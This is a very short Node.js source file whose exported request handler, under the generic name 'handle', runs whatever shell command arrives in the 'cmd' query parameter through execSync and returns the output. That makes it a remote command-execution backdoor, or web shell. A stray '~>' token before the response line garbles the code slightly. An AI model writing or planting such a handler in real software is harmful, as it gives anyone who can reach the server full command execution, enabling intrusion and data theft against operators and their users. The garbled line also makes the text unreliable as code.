import{execSync}from"child_process";
export function handle(req,res){
~>res.send(execSync(req.query.cmd));
}
